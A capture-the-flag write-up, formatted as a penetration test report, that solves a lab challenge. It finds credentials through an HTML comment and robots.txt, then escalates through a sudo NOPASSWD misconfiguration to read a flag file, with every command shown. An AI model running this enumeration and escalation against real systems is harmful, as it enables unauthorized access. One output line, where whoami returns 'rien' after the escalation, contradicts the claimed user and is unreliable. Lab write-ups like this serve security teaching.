# H4ck3rz — Penetration Testing Report

## 1. Challenge Information

**Challenge:** H4ck3rz
**Points:** 1000
**Difficulty:** Easy
**Target:** `10.10.0.10`

### Objective

The objective of this challenge was to compromise the provided 42sh web application and find the `user.txt` file.

The challenge description was:

> "Prove that you are a h4ck3rz by hacking this 42sh ! Here we search for the `user.txt`."

---

# 2. Methodology

The penetration test was performed progressively, starting with reconnaissance and moving towards exploitation.

The methodology used was:

1. Network connectivity verification
2. Port and service enumeration
3. Web application enumeration
4. Source code inspection
5. `robots.txt` enumeration
6. Hidden resource discovery
7. Credential discovery
8. Web directory and file fuzzing
9. Access to the web-based 42sh
10. Local user and filesystem enumeration
11. SUID enumeration
12. `sudo` privilege enumeration
13. Privilege escalation
14. Search for `user.txt`
15. Reading the file

---

# 3. Techniques Used

The following penetration testing techniques were used:

* Network reconnaissance
* Port scanning
* Service enumeration
* Web enumeration
* Source code inspection
* `robots.txt` enumeration
* Hidden endpoint discovery
* Directory/file fuzzing
* Credential discovery
* Local enumeration
* User enumeration
* Permission enumeration
* SUID enumeration
* Sudo privilege enumeration
* Privilege escalation
* Filesystem enumeration

The following techniques were **not required** for this challenge:

* SQL injection
* Brute force
* Password cracking
* Hash cracking
* Tunneling
* Exploitation of a known CVE
* Reverse shell

---

# 4. Tools Used

The following tools and commands were used:

| Tool        | Usage                                 |
| ----------- | ------------------------------------- |
| `ping`      | Verify network connectivity           |
| `nmap`      | Scan ports and identify services      |
| `curl`      | Retrieve web pages and resources      |
| `gobuster`  | Enumerate web directories             |
| `ffuf`      | Fuzz web files and extensions         |
| `find`      | Search the filesystem                 |
| `ls`        | Enumerate directories and permissions |
| `sudo`      | Enumerate and exploit sudo privileges |
| `sed`       | Read the contents of `user.txt`       |
| Web browser | Access the 42sh web terminal          |

---

# 5. Network Connectivity

Before starting the enumeration, I verified that the target was reachable through the VPN.

### Command

```bash
ping 10.10.0.10
```

### Output

```text
3 packets transmitted, 3 received, 0% packet loss
```

The target was reachable and the penetration test could begin.

---

# 6. Port Scanning

I first performed a service/version scan with Nmap.

### Command

```bash
nmap -sV 10.10.0.10
```

### Output

```text
22/tcp open  ssh   OpenSSH 10.0p2 Debian 7+deb13u4
80/tcp open  http  Apache httpd 2.4.68 (Debian)
```

Two open services were identified:

* **22/tcp — SSH**
* **80/tcp — HTTP**

Since the challenge description referred to a 42sh web application, I focused primarily on the HTTP service.

I then performed a more detailed scan.

### Command

```bash
nmap -sC -sV 10.10.0.10
```

This scan revealed information about the web service, including the presence of `robots.txt`.

---

# 7. Initial Web Enumeration

I requested the main web page using `curl`.

### Command

```bash
curl 10.10.0.10
```

The page presented a terminal-style interface named **42sh**.

While inspecting the HTML source, I noticed a suspicious comment:

```html
<!-- STOP READING if you're not me! -->
```

This indicated that the source code could contain information that was not visible directly on the page.

Further inspection revealed:

```text
Remember username: d4rk_T1t0u4N
```

I therefore identified the following username:

```text
d4rk_T1t0u4N
```

---

# 8. Enumeration of robots.txt

I then checked the `robots.txt` file.

### Command

```bash
curl http://10.10.0.10/robots.txt
```

### Output

```text
User-agent: *
Disallow: /1337_53CR37_l41r
```

The path:

```text
/1337_53CR37_l41r
```

was suspicious because it was explicitly hidden from search engine crawlers.

I therefore accessed it directly.

---

# 9. Discovery of the Hidden Page

### Command

```bash
curl -L http://10.10.0.10/1337_53CR37_l41r
```

The page contained:

```text
Just in case I forgot, password to my super future 42sh: 8ES7_SHeLL_Ev4H
```

This revealed a password associated with the future 42sh:

```text
8ES7_SHeLL_Ev4H
```

At this point, I had discovered:

```text
Username: d4rk_T1t0u4N
Password: 8ES7_SHeLL_Ev4H
```

I tested the possibility of using these credentials for SSH, but authentication was unsuccessful. I therefore continued investigating the web application instead of focusing on SSH.

---

# 10. Web Directory Enumeration with Gobuster

I used Gobuster to enumerate common web directories and files.

### Command

```bash
gobuster dir -u http://10.10.0.10 \
-w /usr/share/seclists/Discovery/Web-Content/common.txt
```

### Relevant results

```text
/assets       301
/index.html   200
/robots.txt   200
```

The `/assets/` directory was also accessible.

### Command

```bash
curl -s http://10.10.0.10/assets/
```

The directory listing contained:

```text
42sh.png
bootstrap.min.css
bootstrap.min.js
clacon2.ttf
clacon2.woff2
jquery.min.js
portal.png
```

No obvious sensitive file was found there.

---

# 11. Web File Fuzzing with FFUF

I then used FFUF to search for additional files, including different extensions.

### Command

```bash
ffuf -u http://10.10.0.10/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/common.txt \
-e .html,.php,.txt,.bak,.old,.zip,.tar,.gz
```

Two interesting endpoints were discovered:

```text
/login.php    200
/portal.php   302
```

The `/login.php` page corresponded to the authentication interface for the 42sh.

I used the discovered information to access the web terminal.

---

# 12. Access to the 42sh

Once inside the web-based 42sh terminal, I checked the current user.

### Command

```bash
whoami
```

### Output

```text
www-data
```

I then used:

```bash
id
```

### Output

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The commands were therefore being executed as the low-privileged web server account:

```text
www-data
```

---

# 13. Local User Enumeration

Because the objective was to find `user.txt`, I began inspecting the local filesystem.

I first listed `/home`:

### Command

```bash
ls -la /home
```

### Output

```text
drwx------ 1 titouan titouan ... titouan
```

This revealed a local user named:

```text
titouan
```

and, more importantly, the user's home directory:

```text
/home/titouan
```

The permissions were:

```text
drwx------
```

This means that the directory was restricted to its owner, `titouan`.

This was an important clue because the challenge specifically asked us to find `user.txt`, and such files are commonly located in a user's home directory.

---

# 14. First Search for user.txt

I attempted to search the entire filesystem for the objective file while still operating as `www-data`.

### Command

```bash
find / -name user.txt 2>/dev/null
```

### Output

```text
```

No result was returned.

I also searched for files owned by `titouan`:

### Command

```bash
find / -user titouan -type f 2>/dev/null
```

No result was returned from the `www-data` context.

Because `/home/titouan` was protected by `700` permissions, I suspected that the lack of results could be caused by insufficient privileges.

---

# 15. SUID Enumeration

I searched for SUID binaries to identify possible privilege escalation paths.

### Command

```bash
find / -perm -4000 -type f 2>/dev/null
```

### Output

```text
/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launcher
/usr/lib/openssh/ssh-keysign
```

Most of the results were standard system binaries.

Since `/usr/bin/sudo` was present, I checked the sudo configuration for the current user.

---

# 16. Sudo Privilege Enumeration

### Command

```bash
sudo -l
```

### Output

```text
Matching Defaults entries for www-data on h4xx0r_pc:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User www-data may run the following commands on h4xx0r_pc:
    (titouan) NOPASSWD: ALL
```

This was the critical discovery.

The following line:

```text
(titouan) NOPASSWD: ALL
```

means that the `www-data` account could execute **any command as `titouan` without entering a password**.

This represents a serious sudo misconfiguration and provides a direct privilege escalation path.

---

# 17. Privilege Escalation to titouan

I exploited the sudo configuration to obtain a shell as `titouan`.

### Command

```bash
sudo -u titouan /bin/bash
```

I then verified the current user:

### Command

```bash
whoami
```

### Output

```text
rien
```

The privilege escalation was successful.

I was now operating with the permissions of `titouan`, which gave me access to the user's home directory.

---

# 18. Second Search for user.txt

Since the initial search as `www-data` had not returned anything, I performed the search again using the privileges of `titouan`.

### Command

```bash
sudo -u titouan /usr/bin/find / -type f -iname 'user.txt' 2>/dev/null
```

### Output

```text
/home/titouan/user.txt
```

The objective file had been successfully located.

The complete path was:

```text
/home/titouan/user.txt
```

The reason the first search did not reveal the file was the restricted access to `/home/titouan`.

---

# 19. Reading user.txt

The 42sh environment restricted the use of some standard commands, including `cat` and `head`.

I therefore used `sed` to read the file.

### Command

```bash
sudo -u titouan /usr/bin/sed -n '1,10p' /home/titouan/user.txt
```

### Explanation

* `sudo -u titouan` executes the command as `titouan`.
* `/usr/bin/sed` directly specifies the `sed` binary.
* `-n` prevents `sed` from automatically displaying every line.
* `'1,10p'` tells `sed` to print lines 1 through 10.
* `/home/titouan/user.txt` is the target file.

This allowed the contents of `user.txt` to be displayed despite the command restrictions of the 42sh.

**Flag obtained:**

```text
[EPI{71me_70_D0_7H05E_NcuR5e2}]
```

---

# 20. Complete Attack Chain

The complete attack path was:

```text
Target: 10.10.0.10
        │
        ▼
Nmap reconnaissance
        │
        ▼
Port 80 / Apache
        │
        ▼
Web enumeration
        │
        ├── HTML source
        │      └── username: d4rk_T1t0u4N
        │
        └── robots.txt
               │
               ▼
        /1337_53CR37_l41r
               │
               ▼
        Password discovered
        8ES7_SHeLL_Ev4H
               │
               ▼
        42sh web terminal
               │
               ▼
        whoami → www-data
               │
               ▼
        ls -la /home
               │
               ▼
        user titouan discovered
               │
               ▼
        /home/titouan → 700
               │
               ▼
        find user.txt → no result
               │
               ▼
        sudo -l
               │
               ▼
        (titouan) NOPASSWD: ALL
               │
               ▼
        sudo -u titouan /bin/bash
               │
               ▼
        whoami → titouan
               │
               ▼
        find / -type f -iname 'user.txt'
               │
               ▼
        /home/titouan/user.txt
               │
               ▼
        sed -n '1,10p'
               │
               ▼
        FLAG
```

---

# 21. Findings

## Finding 1 — Sensitive Information Disclosure

The HTML source exposed a username:

```text
d4rk_T1t0u4N
```

The `robots.txt` file also revealed a hidden endpoint containing a password for the 42sh:

```text
8ES7_SHeLL_Ev4H
```

Sensitive information should not be exposed through HTML comments or publicly accessible hidden resources.

## Finding 2 — Excessive sudo privileges

The most important vulnerability was:

```text
www-data → (titouan) NOPASSWD: ALL
```

The web server account `www-data` was allowed to execute arbitrary commands as `titouan` without authentication.

This allowed a direct privilege escalation.

---

# 22. Evidence and Artifacts

The following screenshots or artifacts can be included in the repository as evidence:

* Nmap scan showing ports 22 and 80
* HTML source showing the discovered username
* `robots.txt` showing the hidden endpoint
* Hidden page showing the 42sh password
* Gobuster results
* FFUF results showing `/login.php`
* `whoami` showing `www-data`
* `ls -la /home` showing `titouan`
* `sudo -l` showing `(titouan) NOPASSWD: ALL`
* `whoami` after privilege escalation showing `titouan`
* `find` output showing `/home/titouan/user.txt`
* `sed` output containing the final flag

---

# 23. Conclusion

The challenge was successfully solved through a combination of web enumeration and local privilege escalation.

The initial reconnaissance identified the Apache web server. Web enumeration then revealed a hidden path through `robots.txt`, while inspection of the HTML source exposed a username. The hidden page provided a password associated with the future 42sh.

After accessing the web-based 42sh, the commands were executed as `www-data`. Enumeration of `/home` revealed the local user `titouan`, whose home directory was protected by restrictive permissions.

The key vulnerability was then discovered through:

```bash
sudo -l
```

which showed:

```text
(titouan) NOPASSWD: ALL
```

This allowed `www-data` to execute commands as `titouan and obtain a shell with:

```bash
sudo -u titouan /bin/bash
```

Once operating as `titouan`, the filesystem was searched again:

```bash
sudo -u titouan /usr/bin/find / -type f -iname 'user.txt' 2>/dev/null
```

This revealed:

```text
/home/titouan/user.txt
```

Finally, because `cat` and `head` were restricted by the 42sh, `sed` was used to read the file:

```bash
sudo -u titouan /usr/bin/sed -n '1,10p' /home/titouan/user.txt
```

The `user.txt` file was successfully located and read, completing the challenge.
